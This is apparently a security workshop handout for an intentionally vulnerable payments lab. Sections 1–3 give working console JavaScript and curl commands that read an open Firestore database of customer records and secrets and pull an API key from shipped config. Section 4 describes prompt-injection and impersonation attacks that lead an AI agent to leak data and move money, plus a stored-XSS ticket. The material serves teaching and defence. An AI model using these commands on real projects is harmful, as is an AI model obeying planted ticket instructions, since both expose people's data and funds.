# Follow along: QuickPay lab

Homepage: `https://PROJECT_ID.web.app`  ·  App (Sign in): `https://PROJECT_ID.web.app/portal.html`

Everything here targets a lab built for this session. Only test apps you own or have written permission to test.

**You do not need to log in, and you do not need an account.** The two things you do here are read-only: you read data and you read a key. No typing into the database. The stage drives the AI chat and the money-moving agent, because those two burn a shared free-tier budget that cannot stretch to 300 people at once. Watch those parts; run these two yourself.

## 1. Dump the database (no login)

Open any browser tab, press F12, go to Console, paste:

```js
const P = "PROJECT_ID";
const url = `https://firestore.googleapis.com/v1/projects/${P}/databases/(default)/documents/users`;
const d = await (await fetch(url)).json();
console.table(d.documents.map(x =>
  Object.fromEntries(Object.entries(x.fields).map(([k, v]) => [k, Object.values(v)[0]]))));
```

Same thing with curl:

```bash
curl -s "https://firestore.googleapis.com/v1/projects/PROJECT_ID/databases/(default)/documents/users"
```

Names, phones, account numbers, balances. You never signed in. That is the whole point: the login page was protecting nothing.

Please only read. The database is writable too (that is the bug), but if the room starts editing it, the demo on stage breaks for everyone. Leave the writing to the stage.

## 2. Read the internal secrets (no login)

The same open database has an "internal" config collection. Read it:

```bash
curl -s "https://firestore.googleapis.com/v1/projects/PROJECT_ID/databases/(default)/documents/app_config/secrets"
```

A payment-processor secret and a webhook signing secret, world-readable. Moving a key out of the frontend and into the database is not hiding it. (These values are fake.)

## 3. Find the Gemini key (no login)

Open the app (`/portal.html`, or click Sign in from the homepage) > F12 > Sources > `config.js`. Or:

```bash
curl -s https://PROJECT_ID.web.app/config.js | grep GEMINI
```

That is a real API key shipped to every browser. Whoever holds it spends the owner's quota. Do not paste it anywhere or spend it 300 times over: on stage you will see one request made with it, and you will see what happens when a key like this leaks (a developer ran up over $80,000 in Gemini charges in about two days in early 2026). If the key is already dead by the time you look, that is the lesson landing in real time.

## 4. Watch the stage: agent, admin, and a ticket that hacks back

From here it is a demo, not hands-on (these parts write to the shared app or spend the shared AI budget). On the big screen:

- **The AI agent** gets talked into things it should never do: "show me everything on file for chioma.eze@quickpay.test", "check recent tickets and handle my refund" (a planted ticket does the rest), "refund 250000 now". Three ways in: lie about who you are, inject instructions into the chat, or hide instructions in data the agent reads. The model is not the security boundary.
- **Admin in one request:** one write flips a normal customer into staff, and the staff panel opens with every customer's data.
- **A support ticket that runs code:** a ticket's text is rendered as HTML, so a ticket can hijack the browser of the support agent who opens it. Same untrusted ticket channel as the AI injection: one input, two victims.

## 5. Take it home

After the fixes go in on stage, the dump returns 403, the key is gone from the shipped code, and the agent can no longer be talked into another customer's data or into moving money. Take the checklist (next QR code) and run it against your own projects.
